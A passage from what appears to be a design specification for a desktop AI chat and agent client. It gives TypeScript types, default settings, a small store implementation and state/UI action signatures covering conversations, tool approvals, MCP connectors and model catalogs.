  annotations?: Annotation[];
  logprobs?: TokenLogprob[];
  stats?: MessageStats;
  error?: string;
  /** ProviderError.code, EngineErrorCode, "stream_dropped" (failed after ≥ 1 delta) or "interrupted" (app closed mid-turn) */
  errorCode?: string;
  pending?: boolean;
  /** agent tool result (role "tool") */
  toolName?: string;
  toolStatus?: ToolStatus;
  toolMeta?: ToolMeta;
  /** BlobRefs */
  toolImages?: string[];
  toolDurationMs?: number;
  /** a file change from this tool was reverted */
  undone?: boolean;
  /** compaction summary (role "user") */
  summary?: boolean;
  /** UI-only notice row (role "system"); never sent to a model */
  notice?: boolean;
  /** sent from a remote device */
  via?: MessageVia;
  /** a debug record exists in the debug store */
  hasDebug?: boolean;
  /** reserved for multi-model compare (C11, Later); v1 never sets it */
  compareGroup?: string;
  artifactIds?: string[];
}

/* ───────────────────────── conversations */
export interface Todo {
  content: string;
  status: "pending" | "in_progress" | "completed";
}

export interface PlanProposal {
  /** assistant message that called propose_plan */
  msgId: string;
  markdown: string;
  status: "pending" | "approved" | "revised" | "rejected";
  createdAt: number;
}

export interface ChatTools {
  web: boolean;
  /** MCP server ids enabled for this conversation, or "all" enabled servers; [] = none */
  connectors: string[] | "all";
  computer: boolean;
}

export interface ParamState {
  /** which params are sent */
  enabled: Record<string, boolean>;
  /** current values (kept when disabled) */
  values: Record<string, unknown>;
  /** free-form JSON deep-merged into the wire body last */
  extraBody: string;
}

export interface Conversation {
  id: string;
  title: string;
  titleSource: "default" | "auto" | "user";
  mode: ConvMode;
  model: ModelRef;
  systemPrompt: string;
  params: ParamState;
  tools: ChatTools;
  createdAt: number;
  updatedAt: number;
  /** visible path = walk parents from this message; null = empty conversation */
  currentLeafId: string | null;
  pinned?: boolean;
  archived?: boolean;
  tags?: string[];
  projectId?: string;
  assistantId?: string;
  /** not persisted, no memory */
  incognito?: boolean;
  /** absolute folder path (Workspace mode) */
  workspace?: string;
  agentMode?: AgentMode;
  /** "always allow" keys chosen in this conversation (tool names or "run_command:<prefix>") */
  alwaysAllow?: string[];
  todos?: Todo[];
  plan?: PlanProposal;
  /** denormalised for sidebar/title bar without loading messages */
  messageCount: number;
  nextSeq: number;
  /** ≤ 140 chars of the last user/assistant text */
  preview: string;
  totalCost: number;
  totalTokens: number;
  lastContextTokens: number;
  unread?: boolean;
  lastError?: string;
  lastRunAt?: number;
}

/* ───────────────────────── library */
export interface KnowledgeFile {
  id: string;
  name: string;
  /** absolute path when added from disk */
  path?: string;
  mime: string;
  size: number;
  tokens: number;
  chunkCount: number;
  addedAt: number;
}

export interface Project {
  id: string;
  name: string;
  emoji?: string;
  color?: string;
  instructions: string;
  knowledge: KnowledgeFile[];
  defaultModel?: ModelRef;
  defaultAssistantId?: string;
  createdAt: number;
  updatedAt: number;
  archived?: boolean;
}

export interface Assistant {
  id: string;
  name: string;
  emoji: string;
  color?: string;
  description: string;
  model?: ModelRef;
  instructions: string;
  params?: ParamState;
  tools?: Partial<ChatTools>;
  agentMode?: AgentMode;
  /** conversation starters shown on the empty state */
  starters: string[];
  builtIn?: boolean;
  createdAt: number;
  updatedAt: number;
}

export interface PromptTemplate {
  id: string;
  name: string;
  /** text with {{var}}, {{var:default}}, {{var|a|b}}, {{clipboard}}, {{date}}, {{selection}} */
  body: string;
  tags: string[];
  description?: string;
  /** optional slash name, e.g. "commit" → /commit */
  shortcut?: string;
  createdAt: number;
  updatedAt: number;
  lastUsedAt?: number;
  useCount?: number;
}

export interface MemoryItem {
  id: string;
  text: string;
  scope: "global" | { projectId: string };
  source: "user" | "model";
  convId?: string;
  createdAt: number;
  updatedAt: number;
}

export interface KnowledgeChunk {
  id: string;
  projectId: string;
  fileId: string;
  index: number;
  text: string;
  tokens: number;
  heading?: string;
}

export type ArtifactType = "html" | "svg" | "mermaid" | "markdown" | "code" | "react";

export interface ArtifactVersion {
  content: string;
  /** code artifacts: language id */
  language?: string;
  msgId: string;
  createdAt: number;
}

export interface Artifact {
  id: string;
  convId: string;
  title: string;
  type: ArtifactType;
  versions: ArtifactVersion[];
  createdAt: number;
  updatedAt: number;
}

export interface UsageRow {
  /** `${day}|${ref}|${projectId ?? ""}` */
  key: string;
  /** local date YYYY-MM-DD */
  day: string;
  ref: ModelRef;
  providerId: ProviderId;
  projectId?: string;
  requests: number;
  promptTokens: number;
  completionTokens: number;
  cachedTokens: number;
  reasoningTokens: number;
  cost: number;
  /** any part of cost was estimated */
  estimated: boolean;
}

export interface SearchHit {
  convId: string;
  msgId: string;
  role: Role;
  snippet: string;
  /** offset of the match inside snippet */
  matchStart: number;
  matchLength: number;
  createdAt: number;
}

/* ───────────────────────── runs and approvals */
export type RunStatus = "running" | "waiting" | "paused" | "error";

export interface RunState {
  convId: string;
  status: RunStatus;
  turnId: string;
  startedAt: number;
  step: number;
  maxSteps: number;
  /** human text for the status line, e.g. "Running npm test" */
  activity?: string;
  pausedReason?: "max-steps" | "budget";
  error?: string;
}

export interface QueuedInput {
  id: string;
  text: string;
  attachments: Attachment[];
  via?: MessageVia;
  createdAt: number;
}

export type ApprovalRisk = "read" | "write" | "exec" | "network" | "computer" | "external";

/** who is asking, shown on the approval card ("Agent", "MCP · github", "Computer use") */
export type ApprovalSource =
  | { kind: "agent" }
  | { kind: "mcp"; serverId: string; serverName: string }
  | { kind: "computer" }
  | { kind: "custom" };

export type ApprovalPreview =
  | { kind: "command"; command: string; cwd?: string }
  | { kind: "diff"; path: string; hunks: DiffLine[]; added: number; removed: number }
  | { kind: "paths"; paths: string[] }
  | { kind: "computer"; description: string }
  | { kind: "json"; json: string };

export interface PendingApproval {
  callId: string;
  convId: string;
  /** assistant message containing the call */
  msgId: string;
  toolName: string;
  source: ApprovalSource;
  /** "Run command: npm test" */
  title: string;
  /** why approval is needed */
  reason: string;
  risk: ApprovalRisk;
  /** paths outside the workspace */
  outside: string[];
  /** raw JSON arguments, ≤ 16 KB */
  args: string;
  preview?: ApprovalPreview;
  /** "Always allow" is offered */
  canAlways: boolean;
  /** what "always" adds to alwaysAllow, e.g. "write_file" or "run_command:npm" */
  alwaysKey: string;
  createdAt: number;
}

/* ───────────────────────── MCP */
export type McpApprovalPolicy = "ask" | "read-free" | "all-free";

export interface McpServerConfig {
  id: string;
  name: string;
  enabled: boolean;
  transport: "stdio" | "http";
  command?: string;
  args?: string[];
  env?: Record<string, string>;
  cwd?: string;
  url?: string;
  headers?: Record<string, string>;
  approval: McpApprovalPolicy;
  timeoutSeconds?: number;
}

export interface McpTool {
  name: string;
  title?: string;
  description?: string;
  inputSchema?: unknown;
  annotations?: { title?: string; readOnlyHint?: boolean; destructiveHint?: boolean; idempotentHint?: boolean; openWorldHint?: boolean };
}

export interface McpServerState {
  status: "off" | "connecting" | "connected" | "error";
  error?: string;
  tools: McpTool[];
  serverInfo?: { name?: string; version?: string };
  instructions?: string;
}

/* ───────────────────────── providers and models (data) */
export type AuthStyle = { type: "bearer" } | { type: "header"; name: string } | { type: "none" };

/** Persisted in Settings.providers. Never contains secrets. */
export interface ProviderConfig {
  id: ProviderId;
  kind: ProviderKind;
  label: string;
  enabled: boolean;
  baseUrl?: string;
  dialect?: Dialect;
  headers?: Record<string, string>;
  manualModels?: string[];
  hiddenModels?: string[];
  /** "…a1b2", mirror of secret_status for instant UI */
  keyHint?: string;
  lastError?: string;
}

export type Modality = "text" | "image" | "pdf" | "audio" | "video" | "file";

export interface ReasoningCaps {
  control: "effort" | "budget" | "adaptive" | "toggle" | "fixed";
  efforts?: string[];
  budget?: { min: number; max: number };
  canDisable: boolean;
  visible: "full" | "summary" | "none";
  roundTrip?: "signature" | "encrypted" | "reasoning_content" | null;
}

export type CanonicalParam =
  | "temperature" | "topP" | "topK" | "minP" | "topA" | "frequencyPenalty" | "presencePenalty"
  | "repetitionPenalty" | "seed" | "logitBias" | "maxTokens" | "stop" | "verbosity" | "logprobs"
  | "topLogprobs" | "modalities" | "imageConfig" | "reasoning" | "responseFormat" | "tools"
  | "toolChoice" | "parallelToolCalls" | "serviceTier" | "user" | "webSearch" | "promptCache";

export interface ModelCaps {
  input: Modality[];
  output: Modality[];
  tools: boolean;
  toolChoice: boolean;
  parallelTools: boolean;
  reasoning: ReasoningCaps | null;
  structured: "json_schema" | "json_object" | null;
  webSearch: "native" | "plugin" | null;
  promptCaching: "auto" | "explicit" | null;
  contextLength?: number;
  maxOutput?: number;
  /** canonical params accepted; null = unknown → provider default set */
  params: CanonicalParam[] | null;
  source: "provider" | "openrouter-match" | "override" | "default";
}

export interface ModelInfo {
  /** provider-native model id (NOT the ref) */
  id: string;
  name: string;
  description?: string;
  created?: number;
  context_length?: number;
  pricing?: {
    prompt?: string; completion?: string; request?: string; image?: string; web_search?: string;
    internal_reasoning?: string; input_cache_read?: string; input_cache_write?: string;
  };
  architecture?: { modality?: string; input_modalities?: string[]; output_modalities?: string[]; tokenizer?: string };
  top_provider?: { context_length?: number | null; max_completion_tokens?: number | null; is_moderated?: boolean };
  supported_parameters?: string[];
  canonical_slug?: string;
  hugging_face_id?: string;
  ref: ModelRef;
  providerId: ProviderId;
  caps: ModelCaps;
  /** USD per 1M tokens (request/image: USD per unit) */
  price?: { input?: number; output?: number; cacheRead?: number; cacheWrite?: number; request?: number; image?: number; reasoning?: number };
  /** cross-provider grouping key, e.g. "anthropic/claude-sonnet-4.5" */
  family?: string;
  /** local servers: model loaded in memory */
  loaded?: boolean;
  /** OpenRouter catalog id used for enrichment */
  orMatch?: string;
  /** free to use (price 0 or ":free") */
  free?: boolean;
  local?: boolean;
}

/** One OpenRouter endpoint serving a model (GET /models/{id}/endpoints). */
export interface Endpoint {
  name: string;
  model_id?: string;
  provider_name: string;
  tag: string;
  context_length?: number;
  max_completion_tokens?: number | null;
  max_prompt_tokens?: number | null;
  quantization?: string | null;
  service_tier?: string | null;
  pricing?: { prompt?: string; completion?: string; request?: string; image?: string; input_cache_read?: string; discount?: number };
  supported_parameters?: string[];
  supports_tool_choice?: Record<string, boolean>;
  supports_implicit_caching?: boolean;
  status?: number;
  uptime_last_30m?: number | null;
  uptime_last_1d?: number | null;
  latency_last_30m?: number | null;
  throughput_last_30m?: number | null;
}

/** OpenRouter /providers entry. */
export interface ProviderInfo {
  name: string;
  slug: string;
  headquarters?: string | null;
  datacenters?: string[];
  privacy_policy_url?: string | null;
  status_page_url?: string | null;
}

/** Streaming delta contract shared by every dialect parser and the engine. */
export interface StreamDelta {
  /** appended */ content?: string;
  /** appended */ reasoning?: string;
  /** appended */ reasoningDetails?: ReasoningDetail[];
  /** appended (data: URLs or https) */ images?: string[];
  /** replaces: full accumulated list */ toolCalls?: ToolCall[];
  /** appended */ annotations?: Annotation[];
  /** appended */ logprobs?: TokenLogprob[];
}

/* ───────────────────────── settings */
export interface WorkspaceInfo {
  /** absolute path, unique (case-insensitive) */
  path: string;
  name: string;
  lastUsedAt: number;
  pinned?: boolean;
  instructions?: string;
  defaultModel?: ModelRef;
  defaultAgentMode?: AgentMode;
  connectors?: string[] | "all";
  /** user confirmed the Full access explanation for this folder ("Don't ask again") */
  fullAccessConfirmed?: boolean;
}

export interface RemoteSettings {
  enabled: boolean;
  bind: string[];
  port: number;
  requireConfirm: boolean;
  allowAlways: boolean;
  allowEscalation: boolean;
  readOnlyCanStop: boolean;
  keepAwake: boolean;
  extraHosts: string[];
  behindProxy: boolean;
  idleExpiryDays: number;
  maxDevices: number;
}

export type SettingsSection =
  | "general" | "appearance" | "providers" | "models" | "chat-defaults"
  | "agent" | "connectors" | "computer" | "remote" | "keyboard" | "usage" | "data" | "about";

/** Library page tabs (assistants, prompts and memory moved out of Settings) */
export type LibraryTab = "assistants" | "prompts" | "projects" | "memory";

/** what a picked model is for; decides the full picker's title and action labels */
export type ModelPurpose = "conversation" | "default-chat" | "default-workspace" | "assistant" | "utility" | "workspace" | "onboarding";

export interface Settings {
  version: 2;
  // General
  startupMode: ConvMode | "last";
  sendOnEnter: boolean;
  autoTitle: boolean;
  developerMode: boolean;
  notifications: { approvals: boolean; runFinished: boolean; minRunSeconds: number; sound: boolean };
  // Appearance
  theme: "system" | "light" | "dark";
  accent: "indigo" | "blue" | "teal" | "orange" | "pink";
  density: "comfortable" | "compact";
  /** 0.875 – 1.25 */
  fontScale: number;
  /** "" = default mono stack */
  codeFont: string;
  showStats: "hover" | "always" | "never";
  reduceMotion: "system" | "on" | "off";
  // Providers & models
  providers: ProviderConfig[];
  defaultModels: { chat: ModelRef; workspace: ModelRef };
  favorites: ModelRef[];
  /** most recent first, ≤ 12 (maintained by the engine) */
  recentModels: ModelRef[];
  /** model for titles and compaction; null = the conversation's model */
  utilityModel: ModelRef | null;
  enrichFromOpenRouter: boolean;
  preferDirect: boolean;
  /** family → preferred ref */
  familyRoutes: Record<string, ModelRef>;
  hiddenModels: ModelRef[];
  // Chat defaults
  defaultSystemPrompt: string;
  defaultParams: ParamState;
  /** tools new Chat-mode conversations start with (connectors/computer have their own defaults) */
  defaultTools: { web: boolean };
  defaultAssistantId: string | null;
  /** open the Artifacts pane on a turn's first artifact */
  artifactsAutoOpen: boolean;
  // Agent
  defaultAgentMode: AgentMode;
  maxAgentSteps: number;
  agentInstructions: string;
  loadProjectInstructions: boolean;
  attachMentions: boolean;
  /** command prefixes auto-approved in "ask" mode, e.g. "npm test", "git status" */
  commandAllow: string[];
  workspaces: WorkspaceInfo[];
  // Connectors
  mcpServers: McpServerConfig[];
  connectorDefaults: { chat: "none" | "all"; workspace: "none" | "all" };
  // Computer use
  computer: { hideWindow: boolean; maxWidth: number; keepScreens: number; settleMs: number; keepFullScreenshots: number; explainerSeen: boolean };
  // Memory (S)
  memoryEnabled: boolean;
  // Budget
  budget: { dailyUsd: number | null; monthlyUsd: number | null; action: "warn" | "block" };
  // Remote
  remote: RemoteSettings;
  // Desktop
  /** quickAskHotkey is the ONLY source of the desktop.quickAsk binding (never in keybindings); null = off */
  desktop: { closeToTray: boolean; quickAskHotkey: string | null; launchAtLogin: boolean; checkUpdates: boolean; updateChannel: "stable" | "beta" };
  /** commandId → accelerator(s) ("Ctrl+Shift+K"); null = unbound; missing = defaults */
  keybindings: Record<string, string | string[] | null>;
  onboardingDone: boolean;
  dismissedTips: string[];
}
```

`DEFAULT_SETTINGS` (P01, `src/storage/settings.ts`): `version 2`, `startupMode "last"`, `sendOnEnter true`, `autoTitle true`, `developerMode false`, notifications `{approvals:true, runFinished:true, minRunSeconds:30, sound:false}`, `theme "system"`, `accent "indigo"`, `density "comfortable"`, `fontScale 1`, `codeFont ""`, `showStats "hover"`, `reduceMotion "system"`, `providers` = `[{id:"openrouter", kind:"openrouter", label:"OpenRouter", enabled:true, headers:{"X-Title":"RouterChat"}}]` (P03 adds detected local providers at runtime), `defaultModels {chat:"openrouter:openai/gpt-4o-mini", workspace:"openrouter:anthropic/claude-sonnet-4.5"}`, `favorites []`, `recentModels []`, `utilityModel null`, `enrichFromOpenRouter true`, `preferDirect true`, `familyRoutes {}`, `hiddenModels []`, `defaultSystemPrompt ""`, `defaultParams {enabled:{}, values:{}, extraBody:""}` (P03's `normalizeParamState` fills spec defaults wherever params are read), `defaultTools {web:false}`, `defaultAssistantId null`, `artifactsAutoOpen true`, `defaultAgentMode "ask"`, `maxAgentSteps 50`, `agentInstructions ""`, `loadProjectInstructions true`, `attachMentions true`, `commandAllow []`, `workspaces []`, `mcpServers []`, `connectorDefaults {chat:"none", workspace:"all"}`, `computer {hideWindow:true, maxWidth:1280, keepScreens:3, settleMs:600, keepFullScreenshots:20, explainerSeen:false}`, `memoryEnabled false`, `budget {dailyUsd:null, monthlyUsd:null, action:"warn"}`, `remote {enabled:false, bind:[], port:47823, requireConfirm:true, allowAlways:false, allowEscalation:false, readOnlyCanStop:true, keepAwake:true, extraHosts:[], behindProxy:false, idleExpiryDays:7, maxDevices:10}` (empty `bind` = use `remote_interfaces` default), `desktop {closeToTray:false, quickAskHotkey:null, launchAtLogin:false, checkUpdates:true, updateChannel:"stable"}`, `keybindings {}`, `onboardingDone false`, `dismissedTips []`.

### 4.2 Store API (`src/state/*`, implemented by P01)

`src/state/createStore.ts` is written **verbatim by P00** (frozen) so every wave-1 package can use it:

```ts
import { useRef, useSyncExternalStore } from "react";

export interface Store<T> {
  get(): T;
  /** replace state (immutable update); notifies only if the reference changed */
  set(next: T | ((prev: T) => T)): void;
  subscribe(listener: () => void): () => void;
}

export function createStore<T>(initial: T): Store<T> {
  let state = initial;
  const listeners = new Set<() => void>();
  return {
    get: () => state,
    set(next) {
      const value = typeof next === "function" ? (next as (p: T) => T)(state) : next;
      if (Object.is(value, state)) return;
      state = value;
      for (const l of [...listeners]) l();
    },
    subscribe(listener) {
      listeners.add(listener);
      return () => {
        listeners.delete(listener);
      };
    },
  };
}

export function shallowEqual(a: unknown, b: unknown): boolean {
  if (Object.is(a, b)) return true;
  if (typeof a !== "object" || typeof b !== "object" || a === null || b === null) return false;
  if (Array.isArray(a) !== Array.isArray(b)) return false;
  const ka = Object.keys(a);
  const kb = Object.keys(b);
  if (ka.length !== kb.length) return false;
  for (const k of ka) {
    if (!Object.prototype.hasOwnProperty.call(b, k)) return false;
    if (!Object.is((a as Record<string, unknown>)[k], (b as Record<string, unknown>)[k])) return false;
  }
  return true;
}

/** useSyncExternalStore + selector; re-renders only when `equal(prevSlice, nextSlice)` is false (default Object.is). */
export function useStore<T, S>(store: Store<T>, selector: (s: T) => S, equal: (a: S, b: S) => boolean = Object.is): S {
  const cache = useRef<{ state: T; selector: (s: T) => S; slice: S } | null>(null);
  const getSnapshot = (): S => {
    const state = store.get();
    const c = cache.current;
    if (c && Object.is(c.state, state) && c.selector === selector) return c.slice;
    const slice = selector(state);
    if (c && equal(c.slice, slice)) {
      cache.current = { state, selector, slice: c.slice };
      return c.slice;
    }
    cache.current = { state, selector, slice };
    return slice;
  };
  return useSyncExternalStore(store.subscribe, getSnapshot, getSnapshot);
}
```

P01 implements the rest:

```ts
// src/state/stores.ts
export interface ConvState { byId: Record<string, Conversation>; loaded: boolean }
export interface ConvMessages { byId: Record<string, ChatMessage>; status: "loading" | "ready" | "error"; error?: string }
export interface MsgState { byConv: Record<string, ConvMessages> }
export interface RunStoreState { runs: Record<string, RunState>; approvals: Record<string, PendingApproval>; queued: Record<string, QueuedInput[]> }
export interface McpState { states: Record<string, McpServerState> }
export interface LibraryState { projects: Record<string, Project>; assistants: Record<string, Assistant>; prompts: Record<string, PromptTemplate>; memory: Record<string, MemoryItem>; loaded: boolean }
export interface ArtifactState { byId: Record<string, Artifact> }
// ModelPurpose and LibraryTab are defined in src/core/types.ts
export type Overlay =
  | { kind: "lightbox"; src: string }
  | { kind: "json"; title: string; data: unknown }
  | { kind: "confirm"; title: string; message: string; confirmLabel: string; danger?: boolean; onConfirm: () => void; requireText?: string }
  | { kind: "computer-explainer"; convId: string }
  | { kind: "shortcuts" }
  | { kind: "approval-review"; callId: string }
  /** convId set → "conversation" purpose applies the pick to that conversation itself; otherwise onPick receives it */
  | { kind: "model-picker"; convId: string | null; purpose: ModelPurpose; current?: ModelRef; onPick?: (ref: ModelRef | null) => void }
  /** rendered by the component registered with registerOverlay(id) (P02 §4.6.7) */
  | { kind: "custom"; id: string; props?: Record<string, unknown> };
export type Page =
  | { kind: "app" }
  | { kind: "settings"; section: SettingsSection; anchor?: string }
  | { kind: "library"; tab: LibraryTab; itemId?: string }
  | { kind: "onboarding"; step: number };
export interface UiState {
  /** sidebar mode switch */
  view: ConvMode;
  activeId: string | null;
  lastActive: Record<ConvMode, string | null>;
  sidebar: { open: boolean; width: number };
  inspector: { open: Record<ConvMode, boolean>; tab: Record<ConvMode, string>; width: number; fullscreen: boolean };
  page: Page;
  palette: { open: boolean; query: string };
  overlay: Overlay | null;
  /** sidebar multi-selection */
  selection: string[];
  /** sidebar tag filter (null = all) */
  tagFilter: string | null;
  /** incremented to request composer focus */
  focusComposer: number;
  /** jump target after search */
  highlight: { convId: string; msgId: string; at: number } | null;
  artifact: { id: string | null; version: number | null };
  /** "What's new" / migration notice (Markdown-free plain text + optional bullet list) */
  notice: { title: string; lines: string[] } | null;
  /** set by P07 when an update is ready; rendered as the sidebar update banner by P09 */
  update: { version: string; notes?: string } | null;
  /** desktop integration status shown by settings/onboarding */
  desktop: { quickAskError: string | null };
  /** navigator.onLine combined with the last cloud network error */
  online: boolean;
}
export const settingsStore: Store<Settings>;
export const convStore: Store<ConvState>;
export const msgStore: Store<MsgState>;
export const runStore: Store<RunStoreState>;
export const uiStore: Store<UiState>;
export const mcpStore: Store<McpState>;
export const libraryStore: Store<LibraryState>;
export const artifactStore: Store<ArtifactState>;
// catalogStore is owned by P03: src/providers/catalog.ts exports `catalogStore: Store<CatalogState>` built with createStore.

// src/state/stream.ts
export interface LiveMessage {
  convId: string; msgId: string;
  content: string; reasoning: string; reasoningDetails: ReasoningDetail[];
  toolCalls: ToolCall[]; images: string[]; annotations: Annotation[]; logprobs: TokenLogprob[];
  status?: string;          // provider status line ("Searching the web…")
  startedAt: number; firstTokenAt?: number;
  version: number;
}
export const streamStore: {
  begin(convId: string, msgId: string): void;
  push(msgId: string, d: StreamDelta): void;     // O(1) append; schedules one flush (rAF when visible, MessageChannel when hidden; §3.2)
  status(msgId: string, text: string): void;
  get(msgId: string): LiveMessage | undefined;
  end(msgId: string): void;                       // removes buffer after final message is in msgStore
  subscribe(msgId: string, fn: () => void): () => void;
  onAny(fn: (msgIds: string[]) => void): () => void;   // remote/quick taps; called once per flush with the msgIds that changed
  /** called once per flush (engine uses it for the 2 s snapshot check) */
  onFlush(fn: () => void): () => void;
};

// src/state/actions.ts
export class BootstrapError extends Error { constructor(public code: "db_blocked" | "quota" | "open_failed" | "migration_failed" | "version_newer", message: string, public cause?: unknown) }
/** open DB, migrate (≤ 2 attempts, §3.3), mark interrupted pending messages, load metas+library+artifacts index, restore ui layout, apply startup mode,
 *  request persistent storage, register visibilitychange/pagehide flush. Throws BootstrapError (P99 shows the recovery screen). */
export function bootstrapState(onProgress?: (p: { done: number; total: number }) => void): Promise<void>;
/** Applies defaults (§1.2: settings → workspace → project → assistant, increasing priority; `defaultTools.web` for Chat mode).
 *  Reuse rule: when `opts.reuseEmpty` is true AND the active conversation exists, has messageCount === 0, is not incognito, and has the same
 *  mode, workspace (case-insensitive), projectId and assistantId as the resolved new conversation would, that conversation is returned
 *  (patched with `init`) instead of creating another. Otherwise always creates. `activate` (default true) calls setActive. */
export function newConversation(init?: Partial<Conversation>, opts?: { activate?: boolean; reuseEmpty?: boolean }): Conversation;
export function updateConversation(id: string, fn: (c: Conversation) => Conversation, opts?: { touch?: boolean }): void;
export function deleteConversations(ids: string[]): { undo(): void };
export function setArchived(ids: string[], archived: boolean): void;
export function setActive(id: string | null): Promise<void>;     // switches view to its mode, loads messages, clears unread
export function ensureMessages(convId: string): Promise<void>;
export function getMessage(convId: string, msgId: string): ChatMessage | undefined;
export function getPath(convId: string): ChatMessage[];          // root → leaf (from msgStore; [] if not loaded)
export function appendMessage(convId: string, msg: Omit<ChatMessage, "convId" | "seq" | "parentId"> & { parentId?: string | null }, opts?: { setLeaf?: boolean }): ChatMessage;
export function patchMessage(convId: string, msgId: string, patch: Partial<ChatMessage>, opts?: { persist?: "now" | "idle" | "none" }): void;
export function deleteMessage(convId: string, msgId: string): { undo(): void };
export function clearMessages(convId: string): { undo(): void };
export function setLeaf(convId: string, leafId: string | null): void;
export function selectSibling(convId: string, msgId: string, target: number | "prev" | "next"): void;
export function siblingsOf(convId: string, msgId: string): { index: number; count: number; ids: string[] };
export function branchToNew(convId: string, msgId: string): Conversation;
export function markUnread(convId: string, unread: boolean): void;
export function updateSettings(patch: Partial<Settings> | ((s: Settings) => Settings)): void;
export function touchWorkspace(path: string): WorkspaceInfo;     // add/update settings.workspaces, lastUsedAt = now
export function upsertArtifact(a: Artifact): void;
export function deleteArtifact(id: string): void;
export function recordUsage(convId: string, msg: ChatMessage): void;
export function queryUsage(fromDay: string, toDay: string): Promise<UsageRow[]>;
export function saveDraft(convId: string, text: string): void;
export function loadDraft(convId: string): Promise<string>;
export function saveLayout(): void;                               // persists sidebar/inspector layout to kv
export function kvGet<T>(key: string): Promise<T | undefined>;
export function kvSet(key: string, value: unknown): Promise<void>;
export function legacyApiKey(): string;                           // v0.3 apiKey (from the untouched v1 settings key) or ""
export function clearLegacyApiKey(): void;                        // blanks apiKey in the v1 settings backup
export function flushPersistence(): Promise<void>;
/** quit/update hooks (§3.12): the engine and the remote bridge register; P07 runs them before desktop_quit / install */
export function registerBeforeQuit(fn: () => Promise<void> | void): () => void;
export function runBeforeQuitHooks(): Promise<void>;              // runs all, each with a 2 s timeout, never throws
/** keep a conversation's messages loaded regardless of the LRU (reasons: "run" (engine), "remote" (P16), "quick" (P07)) */
export function pinMessages(convId: string, reason: "run" | "remote" | "quick", pinned: boolean): void;
export function setOnline(online: boolean): void;                 // P03 reports cloud network failures/recoveries via deps; P99 wires navigator events
// engine-only run actions (P08 is the only caller)
export function setRun(convId: string, run: RunState | null): void;
export function patchRun(convId: string, patch: Partial<RunState>): void;
export function addApproval(a: PendingApproval): void;
export function removeApproval(callId: string): void;
export function enqueueInput(convId: string, q: QueuedInput): void;
export function dequeueInput(convId: string, id?: string): QueuedInput | undefined;   // first when id omitted
// blobs
export function ingestDataUrl(dataUrl: string, opts?: { thumb?: boolean; memoryOnly?: boolean }): Promise<BlobRef>;   // memoryOnly for incognito
export function ingestBytes(bytes: ArrayBuffer | Blob, mime: string, opts?: { gzip?: boolean; thumb?: boolean; memoryOnly?: boolean }): Promise<BlobRef>;
export function readBlobText(ref: BlobRef): Promise<string | null>; // un-gzips text snapshots
export function resolveBlobForApi(ref: string): Promise<string>;   // BlobRef → data: URL (passes https/data through); decodes without fetch()
export function applyScreenshotRetention(convId: string): Promise<void>;   // replaces full screenshots beyond settings.computer.keepFullScreenshots with thumbs
// debug
export function saveDebug(convId: string, msgId: string, request: unknown, response?: unknown): void;
export function getDebug(msgId: string): Promise<{ full: boolean; request: unknown; response?: unknown } | null>;
// data
export function exportAll(opts?: { compatible?: boolean }): Promise<Blob>;   // v2 full backup (default) or v0.3-compatible (§3.3)
export function exportConversation(convId: string, format: "markdown" | "json" | "html"): Promise<Blob>;
export function importFile(file: File, opts?: { replaceLibrary?: boolean }): Promise<{ conversations: number; assistants: number; prompts: number; projects: number; skipped: number }>;
export function storageUsage(): Promise<{ chats: number; blobs: number; debug: number; total: number }>;
export function storagePersisted(): Promise<boolean>;
export function requestPersistentStorage(): Promise<boolean>;
export function clearDebugData(): Promise<void>;
export function rebuildSearchIndex(): Promise<void>;              // drops search-index meta in kv and restarts the worker
export function deleteAllConversations(): Promise<void>;
/** recovery screen (P99): raw dump of every object store + the legacy key, works even when migration failed */
export function exportRawBackup(): Promise<Blob>;
/** recovery screen: optionally writes exportRawBackup() via backup_write, then deletes and recreates the database */
export function resetDatabase(opts: { backup: boolean }): Promise<{ backupPath?: string }>;

// src/state/ui.ts (UI actions; the only way to change uiStore)
export function setView(view: ConvMode): void;                    // opens lastActive[view] / most recent / empty state (§1.2)
export function openPage(page: Page): void;
export function closePage(): void;                                // back to { kind: "app" }
export function openSettings(section?: SettingsSection, anchor?: string): void;
export function openLibrary(tab?: LibraryTab, itemId?: string): void;
export function openOverlay(o: Overlay): void;
export function closeOverlay(): void;
/** opens the full picker for a purpose and resolves with the chosen ref, or null if dismissed */
export function pickModel(purpose: ModelPurpose, opts?: { current?: ModelRef; convId?: string | null }): Promise<ModelRef | null>;
export function confirm(o: { title: string; message: string; confirmLabel: string; danger?: boolean; requireText?: string }): Promise<boolean>;
export function setPalette(open: boolean, query?: string): void;
export function setSidebar(patch: Partial<UiState["sidebar"]>): void;
export function setInspector(mode: ConvMode, patch: { open?: boolean; tab?: string; width?: number; fullscreen?: boolean }): void;
export function setSelection(ids: string[]): void;
export function setTagFilter(tag: string | null): void;
export function requestComposerFocus(): void;
export function highlightMessage(convId: string, msgId: string): void;   // setActive if needed + flash
export function openArtifact(id: string | null, version?: number | null): void;   // also opens the Artifacts pane
export function setNotice(n: UiState["notice"]): void;
export function setUpdateAvailable(u: UiState["update"]): void;
export function setDesktopStatus(patch: Partial<UiState["desktop"]>): void;
// src/storage/settings.ts (no IndexedDB import; used by the quick window)
export const DEFAULT_SETTINGS: Settings;
export function loadSettings(): Settings;                         // v2 key, or migrated from v1, or defaults
export function saveSettings(s: Settings): void;                  // immediate write; settingsStore subscription debounces 300 ms
// src/storage/fixtures.ts (dev only)
export function seedPerfFixtures(n: number): Promise<{ bigConvId: string; smallConvIds: string[] }>;

// src/state/library.ts
export function upsertProject(p: Project): void;       export function deleteProject(id: string): void;
export function upsertAssistant(a: Assistant): void;   export function deleteAssistant(id: string): void;
export function upsertPrompt(p: PromptTemplate): void; export function deletePrompt(id: string): void;
export function markPromptUsed(id: string): void;
export function upsertMemory(m: MemoryItem): void;     export function deleteMemory(id: string): void;
export function putKnowledgeChunks(projectId: string, fileId: string, chunks: KnowledgeChunk[]): Promise<void>;
export function deleteKnowledgeFile(projectId: string, fileId: string): Promise<void>;
export const BUILTIN_ASSISTANTS: Assistant[];          // 8 starters (code reviewer, translator, SQL helper, regex, commit message, writing editor, explain like I'm new, research summarizer)

// src/state/selectors.ts (pure, memoized)
export function selectSidebarGroups(view: ConvMode, convs: ConvState, settings: Settings, lib: LibraryState, runs: RunStoreState, opts: { showArchived: boolean }): SidebarGroup[];
export interface SidebarGroup { id: string; kind: "project" | "pinned" | "date" | "workspace" | "archived"; title: string; subtitle?: string; convIds: string[]; collapsible: boolean; workspacePath?: string; projectId?: string }
export type ConvStatus = "idle" | "running" | "needs-you" | "unread" | "error";
